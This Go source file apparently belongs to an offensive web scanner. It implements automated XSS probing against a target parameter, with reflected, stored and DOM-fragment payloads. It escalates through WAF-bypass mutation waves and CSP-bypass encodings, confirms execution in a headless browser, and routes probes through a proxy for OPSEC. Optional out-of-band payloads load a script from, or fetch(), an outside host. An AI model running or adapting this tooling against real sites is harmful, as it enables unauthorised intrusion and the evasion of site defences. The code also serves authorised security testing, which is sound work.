package validators

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/Autumn-27/artex/payload"
)

// RunXSS 验证 XSS 类（v1=反射+上下文机械断言，执行确认留给浏览器步骤）：
//  1. 反射探针——注入带唯一标记的 SVG/onload payload，断言响应含「未转义」的
//     payload 关键片段（<svg 原样出现、&lt;svg 不算）且与标记同现（排除静态误配）；
//  2. CSP 核查——严格 CSP（script-src/default-src 且无 unsafe-inline）时
//     verdict 降为 warn：反射确认但执行大概率被拦。
//
// verdict：原始反射+宽松 CSP → pass；原始反射+严格 CSP → warn；
// 仅转义反射（&lt;svg）→ fail（带「已转义」结论）；无反射 → fail。
// XSSOptions 是 XSS 验证的可选项：Browser=true 时反射命中后自动跑无头浏览器
// 执行断言（本机无浏览器自动跳过）；ProxyURL 让浏览器探针走平台出口（OPSEC）。
type XSSOptions struct {
	Browser        bool
	ProxyURL       string
	StoreVerifyURL string
	OOBURL         string
	Spec           *TargetSpec
}

func RunXSS(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...XSSOptions) *Result {
	var xo XSSOptions
	for _, o := range opts {
		xo = o
	}
	var spec TargetSpec
	if xo.Spec != nil {
		spec = deriveSpec(*xo.Spec, nil)
	}
	if pIn := strings.ToLower(strings.TrimSpace(spec.ParamIn)); strings.TrimSpace(spec.Method) == "" && (pIn == "json" || pIn == "form" || pIn == "body") {
		spec.Method = http.MethodPost
	}
	marker := "px" + token // 探针标记（payload 内嵌 token，排除响应里恰好同串的误配）
	canaryVal := marker + `q"'<>`
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64

	// Stage 1: Observe reflection context, surviving characters & CSP before synthesizing tailored probes.
	ctxProbe := "html_text"
	surviving := ""
	obsCSP := ""
	cStatus, cBody, cHdr, _, cerr := doSpecProbe(ctx, client, targetURL, param, canaryVal, spec)
	if cerr == nil {
		trackProbeTelemetry(cStatus, cHdr, &wafBlocked, &rateLimited, &retryAfterMs)
		if cHdr != nil {
			obsCSP = strings.Join(cHdr.Values("Content-Security-Policy"), ", ")
		}
		if strings.Contains(cBody, marker) {
			ctxProbe, surviving = payload.DetectXSSContext(cBody, marker)
			spec.DetectedContext = ctxProbe
			spec.SurvivingChars = surviving
			spec.ObservedCSP = obsCSP
		}
	}

	defaults := []string{
		"\"><svg/onload=alert(1)>" + marker + "<",
		"'-alert(1)-'" + marker,
		"<img src=x onerror=alert(1)>" + marker,
		"\" onfocus=alert(1) autofocus=\" " + marker,
		"<details/open/ontoggle=alert(1)>" + marker,
		"javascript:alert(1)//" + marker,
	}
	if strings.TrimSpace(xo.OOBURL) != "" {
		oob := strings.TrimSpace(xo.OOBURL)
		defaults = append(defaults,
			`"><script src="`+oob+`?m=`+marker+`"></script>`,
			`"><img src=x onerror="fetch('`+oob+`?m=`+marker+`')">`,
		)
	}
	if ctxProbe != "none" {
		cands := payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
			VulnClass:      "xss",
			Context:        ctxProbe,
			CSPHeader:      obsCSP,
			Nonce:          marker,
			SurvivingChars: surviving,
		})
		synthesized := make([]string, 0, len(cands)+len(defaults))
		seen := map[string]bool{}
		for _, c := range cands {
			if !seen[c.Payload] {
				seen[c.Payload] = true
				synthesized = append(synthesized, c.Payload)
			}
		}
		for _, d := range defaults {
			if !seen[d] {
				seen[d] = true
				synthesized = append(synthesized, d)
			}
		}
		defaults = synthesized
	}
	payloads := customPayloadsOf(spec, defaults)
	rawTagSignatures := []string{
		"<svg/onload=",
		"<img src=x onerror=",
		"<img/src=1/onerror=",
		"<details/open/ontoggle=",
		"<iframe srcdoc=",
		"<script>alert(",
	}
	var probes []ProbeResult
	rawReflection := false
	escapedReflection := false
	anyNonStrictRaw := false
	anyStrictRaw := false
	matchedPayload := ""
	if len(payloads) > 0 {
		matchedPayload = payloads[0]
	}

	evalPayloads := payloads
	wafWavesDone := 0
	wafStagnant := 0
	wafBudget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
	cspWavesDone := 0
	cspStagnant := 0
	cspBudget := resolveWaveBudget(spec, spec.AdaptiveCSPWaves, spec.UnlimitedCSPWaves)
	domBudget := resolveWaveBudget(spec, spec.DOMCandidates, spec.UnlimitedDOMCands)
	seenEval := make(map[string]bool, len(evalPayloads)+16)
	for _, ep := range evalPayloads {
		seenEval[ep] = true
	}
	browserHeadersForURL := func(rawURL string) map[string]string {
		hdrs := make(map[string]string, len(spec.Headers)+1)
		for k, v := range spec.Headers {
			hdrs[k] = v
		}
		if client != nil && client.Jar != nil {
			if u, err := url.Parse(rawURL); err == nil {
				for _, ck := range client.Jar.Cookies(u) {
					if ck != nil && ck.Name != "" {
						mergeCookieHeaderIfAbsent(hdrs, ck.Name, ck.Value)
					}
				}
			}
		}
		return hdrs
	}
	browserAttempts := 0
	browserNoExecStreak := 0
	browserSkipped := false
	browserNoExec := false
	testedBrowser := make(map[string]bool)
	tryBrowserExec := func(candPayload string) (executed, skipped bool) {
		if !xo.Browser || browserSkipped || testedBrowser[candPayload] {
			return false, browserSkipped
		}
		if !domBudget.unlimited && browserAttempts >= domBudget.maxWaves {
			return false, false
		}
		if spec.DOMCandidates <= 0 && !spec.UnlimitedDOMCands && browserNoExecStreak >= domBudget.stagnationCutoff {
			return false, false
		}
		testedBrowser[candPayload] = true
		browserAttempts++
		paramIn := strings.ToLower(strings.TrimSpace(spec.ParamIn))
		execURL := targetURL
		if paramIn == "" || paramIn == "query" {
			if u, err := injectSpec(targetURL, param, candPayload, spec.RawQueryPreserve); err == nil {
				execURL = u
			}
		}
		bres := ProbeBrowserSpec(ctx, BrowserExecRequest{
			ProbeURL: execURL,
			ProxyURL: xo.ProxyURL,
			Method:   spec.Method,
			ParamIn:  paramIn,
			Param:    param,
			Payload:  candPayload,
			Canary:   marker,
			BaseBody: spec.BaseBody,
			Headers:  browserHeadersForURL(execURL),
		})
		probes = append(probes, ProbeResult{
			Name: "browser_exec", Injected: candPayload, Hit: bres.Executed, Detail: bres.Detail,
		})
		if bres.Executed {
			browserNoExecStreak = 0
			return true, false
		}
		if bres.Skipped {
			browserSkipped = true
			return false, true
		}
		browserNoExec = true
		browserNoExecStreak++
		return false, false
	}

	for idx := 0; idx < len(evalPayloads); idx++ {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		v := evalPayloads[idx]
		status, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, v, spec)
		name := "reflection_raw"
		if err != nil {
			probes = append(probes, ProbeResult{Name: name, Injected: v, Detail: "请求失败: " + err.Error()})
			continue
		}
		trackProbeTelemetry(status, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		if isWAFBlockStatus(status) {
			if len(spec.CustomPayloads) == 0 && wafBudget.canContinue(ctx, wafWavesDone, wafStagnant) {
				added := adaptiveWAFPayloadsWave("xss", spec, marker, "", wafWavesDone, seenEval)
				wafWavesDone++
				if len(added) == 0 {
					wafStagnant++
				} else {
					wafStagnant = 0
					evalPayloads = append(evalPayloads, added...)
				}
			}
			probes = append(probes, ProbeResult{Name: name, Injected: v, Detail: "触发 WAF/限流拦截 (" + itoa(status) + ")，切入自适应 WAF 绕过变异"})
			continue
		}
		if strings.Contains(body, marker) {
			isRaw := false
			if !isNonMarkupContentType(hdr) {
				for _, sig := range rawTagSignatures {
					off := 0
					for {
						pos := strings.Index(body[off:], sig)
						if pos < 0 {
							break
						}
						absIdx := off + pos
						if !inInertHTMLContext(body, absIdx, sig) {
							isRaw = true
							break
						}
						off = absIdx + len(sig)
					}
					if isRaw {
						break
					}
				}
				// Context-aware checks for non-tag breakouts (script block, template literal, attribute breakout, href=javascript:)
				if !isRaw && (strings.Contains(v, "alert('"+marker) || strings.Contains(v, `alert("`+marker) || strings.Contains(v, "'-alert(1)-'") || strings.Contains(v, "${alert(")) {
					if reflectedInScriptContext(body, v) || reflectedInScriptContext(body, "'-alert(1)-'") {
						isRaw = true
					}
				}
				if !isRaw && (strings.Contains(v, "onfocus=alert") || strings.Contains(v, "onmouseover=alert") || strings.Contains(v, "onanimationstart=alert") || strings.Contains(v, "onfocus=") || strings.Contains(v, "oncontentvisibilityautostatechange=")) {
					if reflectedInTagAttrContext(body, v) || reflectedInTagAttrContext(body, "\" onfocus=alert(1) autofocus=\"") {
						isRaw = true
					}
				}
				if !isRaw && (strings.Contains(v, "javascript:alert(") || strings.Contains(v, "java%09script:alert(")) {
					if reflectedInURISink(body, v) || reflectedInURISink(body, "javascript:alert(1)//") {
						isRaw = true
					}
				}
				// Also allow custom/adaptive payload exact unescaped match across all occurrences when marker present outside inert tags/comments
				if !isRaw && strings.Contains(v, "<") {
					off := 0
					for {
						pos := strings.Index(body[off:], v)
						if pos < 0 {
							break
						}
						absIdx := off + pos
						if !inInertHTMLContext(body, absIdx, v) {
							isRaw = true
							break
						}
						off = absIdx + len(v)
					}
				}
			}
			if isRaw {
				rawReflection = true
				matchedPayload = v
				csp := strings.Join(hdr.Values("Content-Security-Policy"), ", ")
				curStrict := strictCSP(csp)
				if curStrict {
					anyStrictRaw = true
				} else {
					anyNonStrictRaw = true
				}
				probes = append(probes, ProbeResult{
					Name: name, Injected: v, Hit: !curStrict,
					Detail: verdictText(!curStrict,
						"payload 未转义原样反射（含 "+marker+" 标记）；CSP "+cspNote(curStrict, csp),
						"payload 未转义原样反射（含 "+marker+" 标记），检测到严格 CSP（"+csp+"）——继续尝试 CSP 绕过 Gadget 与浏览器执行验证",
					),
				})
				if xo.Browser {
					executed, skipped := tryBrowserExec(v)
					if executed {
						note := "浏览器执行断言通过：alert() 真实触发，XSS 执行级证据完整。"
						if curStrict || (anyStrictRaw && !anyNonStrictRaw) {
							note = "浏览器执行断言通过（CSP 绕过执行确认）：strict CSP 下 alert()/DOM sink 仍真实触发。"
						}
						return finalizeResultTelemetry(joinProbes("xss", token, probes, note), spec, wafBlocked, rateLimited, retryAfterMs, surviving)
					}
					if !curStrict && skipped {
						break
					}
				} else if !curStrict {
					break
				}
				if curStrict && len(spec.CustomPayloads) == 0 && cspBudget.canContinue(ctx, cspWavesDone, cspStagnant) {
					addedCSP := 0
					for _, cand := range payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
						VulnClass: "xss",
						CSPHeader: csp,
						WAFVendor: wafVendorOrGeneric(spec.WAFVendor),
						Nonce:     marker,
					}) {
						if strings.Contains(cand.Technique, "csp_") || strings.Contains(cand.Technique, "dom_clobber") || strings.Contains(cand.Technique, "iframe_srcdoc") {
							p := cand.Payload
							if cspWavesDone > 0 {
								if enc := ([]string{"", "double_url", "unicode_fullwidth", "html_entity_dec", "chunked_comment"})[cspWavesDone%5]; enc != "" {
									if tp := payload.TransformWebPayload(p, enc); tp != "" {
										p = tp
									}
								}
							}
							if p != "" && !seenEval[p] {
								seenEval[p] = true
								evalPayloads = append(evalPayloads, p)
								addedCSP++
							}
						}
					}
					cspWavesDone++
					if addedCSP == 0 {
						cspStagnant++
					} else {
						cspStagnant = 0
					}
				}
				continue
			}
			escapedReflection = true
			probes = append(probes, ProbeResult{
				Name: name, Injected: v, Hit: false,
				Detail: "标记有反射但 payload 已被 HTML/JS 转义——不可执行",
			})
		} else {
			probes = append(probes, ProbeResult{Name: name, Injected: v, Detail: "标记无反射"})
		}
	}

	strict := anyStrictRaw && !anyNonStrictRaw

	switch {
	case rawReflection:
		if xo.Browser {
			if browserSkipped {
				r := joinProbes("xss", token, probes, "")
				r.Verdict = VerdictWarn
				r.Marker = ""
				r.Note = "反射确认但执行断言跳过（浏览器不可用或被策略跳过）。"
				r.BlockingLayer = "browser_skipped"
				return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs, surviving)
			}
			if strict {
				r := joinProbes("xss", token, probes, "")
				r.Verdict = VerdictWarn
				r.Marker = ""
				r.Note = "反射确认但严格 CSP 阻止浏览器执行，降级为 warn。"
				r.BlockingLayer = "strict_csp"
				return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs, surviving)
			}
			r := joinProbes("xss", token, probes, "")
			r.Verdict = VerdictFail
			r.Marker = ""
			r.Note = "反射确认但浏览器实测未触发弹窗——payload 在真实 DOM 中不执行，降级为疑似。"
			if browserNoExec {
				r.BlockingLayer = "browser_no_exec"
			}
			return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs, surviving)
		}
		if strict {
			r := joinProbes("xss", token, probes, "")
			r.Verdict = VerdictWarn
			r.Marker = "" // warn 不发 pass 标记
			r.Note = "反射确认但 CSP 严格：执行存疑，用浏览器 MCP 实测或开 Browser 选项验证绕过。"
			r.BlockingLayer = "strict_csp"
			return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs, surviving)
		}
		_ = matchedPayload
		return finalizeResultTelemetry(joinProbes("xss", token, probes, "反射+上下文机验通过；执行级确认建议用浏览器 MCP 运行该 payload 或开 Browser 选项。"), spec, wafBlocked, rateLimited, retryAfterMs, surviving)
	case escapedReflection && strings.TrimSpace(xo.StoreVerifyURL) == "":
		r := joinProbes("xss", token, probes, "")
		r.Note = "参数有回显但已转义——本组探针无法确认 XSS。"
		r.BlockingLayer = "escaped"
		return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs, surviving)
	}

	// Static SPA HTML shell DOM-XSS fallback: even without stage-1 HTTP reflection, probe live DOM in browser.
	if !rawReflection && xo.Browser && !browserSkipped && !isNonMarkupContentType(cHdr) && looksLikeHTMLShell(cHdr, cBody) {
		spaSeeds := []string{
			`<img src=x onerror=alert('` + marker + `')>`,
			`"><svg/onload=alert('` + marker + `')>`,
			`'-alert('` + marker + `')-'`,
			`javascript:alert('` + marker + `')`,
		}
		spaPayloads := customPayloadsOf(spec, spaSeeds)
		for _, sp := range spaPayloads {
			if ctx != nil && ctx.Err() != nil {
				break
			}
			executed, skipped := tryBrowserExec(sp)
			if executed {
				return finalizeResultTelemetry(joinProbes("xss", token, probes, "SPA/DOM XSS 浏览器执行断言通过：静态 HTML 壳下 DOM sink / alert() 真实触发。"), spec, wafBlocked, rateLimited, retryAfterMs, surviving)
			}
			if skipped {
				break
			}
		}
		if (strings.TrimSpace(spec.ParamIn) == "" || strings.EqualFold(spec.ParamIn, "query")) && !browserSkipped {
			for _, sp := range spaPayloads {
				if ctx != nil && ctx.Err() != nil {
					break
				}
				if !domBudget.unlimited && browserAttempts >= domBudget.maxWaves {
					break
				}
				if spec.DOMCandidates <= 0 && !spec.UnlimitedDOMCands && browserNoExecStreak >= domBudget.stagnationCutoff {
					break
				}
				browserAttempts++
				bres := ProbeBrowserSpec(ctx, BrowserExecRequest{
					ProbeURL: targetURL,
					ProxyURL: xo.ProxyURL,
					Method:   http.MethodGet,
					ParamIn:  "fragment",
					Param:    "#" + param,
					Payload:  sp,
					Canary:   marker,
					Headers:  browserHeadersForURL(targetURL),
				})
				probes = append(probes, ProbeResult{
					Name: "browser_dom_fragment", Injected: "#" + sp, Hit: bres.Executed, Detail: bres.Detail,
				})
				if bres.Executed {
					return finalizeResultTelemetry(joinProbes("xss", token, probes, "SPA/DOM XSS (#fragment) 浏览器执行断言通过。"), spec, wafBlocked, rateLimited, retryAfterMs, surviving)
				}
				if bres.Skipped {
					browserSkipped = true
					break
				}
				browserNoExecStreak++
			}
		}
	}

	if !rawReflection && strings.TrimSpace(xo.StoreVerifyURL) != "" {
		storeURL := strings.TrimSpace(xo.StoreVerifyURL)
		storeSpec := deriveSpec(spec, func(s *TargetSpec) {
			s.Method = http.MethodGet
			s.ParamIn = ""
		})
		st, sBody, sHdr, _, sErr := doSpecProbe(ctx, client, storeURL, "", "", storeSpec)
		if sErr == nil && st > 0 {
			trackProbeTelemetry(st, sHdr, &wafBlocked, &rateLimited, &retryAfterMs)
			if strings.Contains(sBody, marker) && !isNonMarkupContentType(sHdr) {
				for _, sig := range rawTagSignatures {
					matchedStored := false
					off := 0
					for {
						pos := strings.Index(sBody[off:], sig)
						if pos < 0 {
							break
						}
						absIdx := off + pos
						if !inInertHTMLContext(sBody, absIdx, sig) {
							matchedStored = true
							break
						}
						off = absIdx + len(sig)
					}
					if matchedStored {
						rawReflection = true
						strict = strictCSP(strings.Join(sHdr.Values("Content-Security-Policy"), ", "))
						landingIdx := len(probes)
						probes = append(probes, ProbeResult{
							Name: "stored_xss_landing", Injected: marker, Hit: !strict,
							Detail: verdictText(!strict, "Stored XSS verified on landing URL ("+marker+")", "Stored XSS reflected on landing URL under strict CSP"),
						})
						if xo.Browser {
							bres := ProbeBrowserSpec(ctx, BrowserExecRequest{
								ProbeURL: storeURL,
								ProxyURL: xo.ProxyURL,
								Method:   http.MethodGet,
								Canary:   marker,
								Headers:  browserHeadersForURL(storeURL),
							})
							probes = append(probes, ProbeResult{Name: "stored_browser_exec", Injected: marker, Hit: bres.Executed, Detail: bres.Detail})
							if bres.Executed {
								return finalizeResultTelemetry(joinProbes("xss", token, probes, "Stored XSS browser execution confirmed"), spec, wafBlocked, rateLimited, retryAfterMs, surviving)
							}
							if !bres.Skipped {
								probes[landingIdx].Hit = false
								r := joinProbes("xss", token, probes, "Stored XSS reflected on landing URL but browser execution failed")
								r.Verdict = VerdictWarn
								r.Marker = ""
								r.BlockingLayer = "browser_no_exec"
								return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs, surviving)
							}
						}
						if !strict {
							return finalizeResultTelemetry(joinProbes("xss", token, probes, "Stored XSS landing verification confirmed"), spec, wafBlocked, rateLimited, retryAfterMs, surviving)
						}
						break
					}
				}
			}
		}
	}
	r := joinProbes("xss", token, probes, "")
	return finalizeResultTelemetry(r, spec, wafBlocked, rateLimited, retryAfterMs, surviving)
}

func cspNote(strict bool, csp string) string {
	if strict {
		return "严格"
	}
	if csp == "" {
		return "缺失（无 CSP 限制）"
	}
	return "宽松"
}

func mergeCookieHeaderIfAbsent(hdrs map[string]string, name, val string) {
	if hdrs == nil || name == "" {
		return
	}
	existing := headerCI(hdrs, "Cookie")
	for _, part := range strings.Split(existing, ";") {
		p := strings.TrimSpace(part)
		if eq := strings.IndexByte(p, '='); eq > 0 && strings.TrimSpace(p[:eq]) == name {
			return
		}
	}
	mergeCookieHeader(hdrs, name, val)
}

func isNonMarkupContentType(hdr http.Header) bool {
	if hdr == nil {
		return false
	}
	ct := strings.ToLower(hdr.Get("Content-Type"))
	nosniff := strings.Contains(strings.ToLower(hdr.Get("X-Content-Type-Options")), "nosniff")
	isXMLOnly := strings.Contains(ct, "application/xml") && !strings.Contains(ct, "xhtml")
	return strings.Contains(ct, "/json") || strings.Contains(ct, "+json") ||
		strings.Contains(ct, "application/octet-stream") || strings.Contains(ct, "text/csv") ||
		(strings.Contains(ct, "text/plain") && nosniff) || isXMLOnly
}

func looksLikeHTMLShell(hdr http.Header, body string) bool {
	if hdr != nil && strings.Contains(strings.ToLower(hdr.Get("Content-Type")), "text/html") {
		return true
	}
	low := strings.ToLower(body)
	if len(low) > 8192 {
		low = low[:8192]
	}
	return strings.Contains(low, "<!doctype html") || strings.Contains(low, "<html") ||
		strings.Contains(low, "<script") || strings.Contains(low, "<div") || strings.Contains(low, "<body")
}

func isNonExecScriptOpenTag(openTag string) bool {
	low := strings.ToLower(openTag)
	for _, attr := range []string{"type=", "type ="} {
		idx := strings.Index(low, attr)
		if idx < 0 {
			continue
		}
		rest := strings.TrimSpace(low[idx+len(attr):])
		var val string
		if len(rest) > 0 && (rest[0] == '"' || rest[0] == '\'') {
			q := rest[0]
			rest = rest[1:]
			if end := strings.IndexByte(rest, q); end >= 0 {
				val = strings.TrimSpace(rest[:end])
			}
		} else {
			if fields := strings.Fields(rest); len(fields) > 0 {
				val = strings.TrimRight(fields[0], ">")
			}
		}
		if val == "" || val == "text/javascript" || val == "application/javascript" || val == "module" || val == "text/ecmascript" || val == "application/ecmascript" {
			return false
		}
		return true
	}
	return false
}

func countUnescapedChar(s string, target byte) int {
	cnt := 0
	for i := 0; i < len(s); i++ {
		if s[i] == target {
			bs := 0
			for j := i - 1; j >= 0 && s[j] == '\\'; j-- {
				bs++
			}
			if bs%2 == 0 {
				cnt++
			}
		}
	}
	return cnt
}

func hasTrailingOddBackslashes(s string) bool {
	bs := 0
	for j := len(s) - 1; j >= 0 && s[j] == '\\'; j-- {
		bs++
	}
	return bs%2 == 1
}

func reflectedInScriptContext(body, sig string) bool {
	if sig == "" {
		return false
	}
	sigClosesScript := strings.Contains(strings.ToLower(sig), "</script")
	off := 0
	for {
		pos := strings.Index(body[off:], sig)
		if pos < 0 {
			return false
		}
		idx := off + pos
		off = idx + len(sig)
		prefix := body[:idx]
		lowPrefix := strings.ToLower(prefix)
		open := strings.LastIndex(lowPrefix, "<script")
		closeTag := strings.LastIndex(lowPrefix, "</script")
		if open < 0 || open <= closeTag {
			continue
		}
		openEnd := strings.IndexByte(prefix[open:], '>')
		if openEnd < 0 {
			continue
		}
		openTag := prefix[open : open+openEnd+1]
		if isNonExecScriptOpenTag(openTag) && !sigClosesScript {
			continue
		}
		if sigClosesScript {
			return true
		}
		scriptBodyPrefix := prefix[open+openEnd+1:]
		sq := countUnescapedChar(scriptBodyPrefix, '\'')
		dq := countUnescapedChar(scriptBodyPrefix, '"')
		bt := countUnescapedChar(scriptBodyPrefix, '`')
		switch {
		case bt%2 == 1:
			if strings.Contains(sig, "${") || (!hasTrailingOddBackslashes(scriptBodyPrefix) && countUnescapedChar(sig, '`') > 0) {
				return true
			}
		case dq%2 == 1:
			if !hasTrailingOddBackslashes(scriptBodyPrefix) && countUnescapedChar(sig, '"') > 0 {
				return true
			}
		case sq%2 == 1:
			if !hasTrailingOddBackslashes(scriptBodyPrefix) && countUnescapedChar(sig, '\'') > 0 {
				return true
			}
		default:
			return true
		}
	}
}

func reflectedInTagAttrContext(body, sig string) bool {
	if sig == "" {
		return false
	}
	off := 0
	for {
		pos := strings.Index(body[off:], sig)
		if pos < 0 {
			return false
		}
		idx := off + pos
		off = idx + len(sig)
		if inInertHTMLContext(body, idx, sig) {
			continue
		}
		prefix := body[:idx]
		open := strings.LastIndexByte(prefix, '<')
		closeBracket := strings.LastIndexByte(prefix, '>')
		if open < 0 || open <= closeBracket {
			continue
		}
		tagPart := prefix[open:]
		var inQuote byte
		for i := 0; i < len(tagPart); i++ {
			ch := tagPart[i]
			if inQuote == 0 {
				if ch == '"' || ch == '\'' {
					inQuote = ch
				}
			} else if ch == inQuote {
				inQuote = 0
			}
		}
		switch inQuote {
		case '"':
			if strings.ContainsRune(sig, '"') {
				return true
			}
		case '\'':
			if strings.ContainsRune(sig, '\'') {
				return true
			}
		default:
			return true
		}
	}
}

func reflectedInURISink(body, sig string) bool {
	if sig == "" {
		return false
	}
	off := 0
	for {
		pos := strings.Index(body[off:], sig)
		if pos < 0 {
			return false
		}
		idx := off + pos
		off = idx + len(sig)
		if inInertHTMLContext(body, idx, sig) {
			continue
		}
		start := idx - 32
		if start < 0 {
			start = 0
		}
		win := strings.ToLower(body[start:idx])
		for _, attr := range []string{"href=", "src=", "action=", "formaction=", "data=", "xlink:href=", "poster=", "background="} {
			if posA := strings.LastIndex(win, attr); posA >= 0 {
				between := strings.TrimSpace(win[posA+len(attr):])
				between = strings.TrimLeft(between, `"'`)
				if strings.TrimSpace(between) == "" {
					return true
				}
			}
		}
	}
}

func inInertHTMLContext(body string, idx int, payloadStr ...string) bool {
	if idx <= 0 || idx > len(body) {
		return false
	}
	prefix := strings.ToLower(body[:idx])
	if openC := strings.LastIndex(prefix, "<!--"); openC >= 0 {
		closeC := strings.LastIndex(prefix, "-->")
		if openC > closeC {
			return true
		}
	}
	for _, tag := range []string{"textarea", "title", "noscript", "template", "style"} {
		if openT := strings.LastIndex(prefix, "<"+tag); openT >= 0 {
			closeT := strings.LastIndex(prefix, "</"+tag)
			if openT > closeT {
				return true
			}
		}
	}
	if openS := strings.LastIndex(prefix, "<script"); openS >= 0 {
		closeS := strings.LastIndex(prefix, "</script")
		if openS > closeS {
			sig := ""
			if len(payloadStr) > 0 {
				sig = strings.ToLower(payloadStr[0])
			}
			if !strings.Contains(sig, "</script") {
				if openEnd := strings.IndexByte(prefix[openS:], '>'); openEnd >= 0 {
					// Inside <script>, HTML tag payloads like <svg/onload=...> do not parse as HTML elements.
					if isNonExecScriptOpenTag(prefix[openS:openS+openEnd+1]) || strings.HasPrefix(strings.TrimSpace(sig), "<") {
						return true
					}
				}
			}
		}
	}
	return false
}
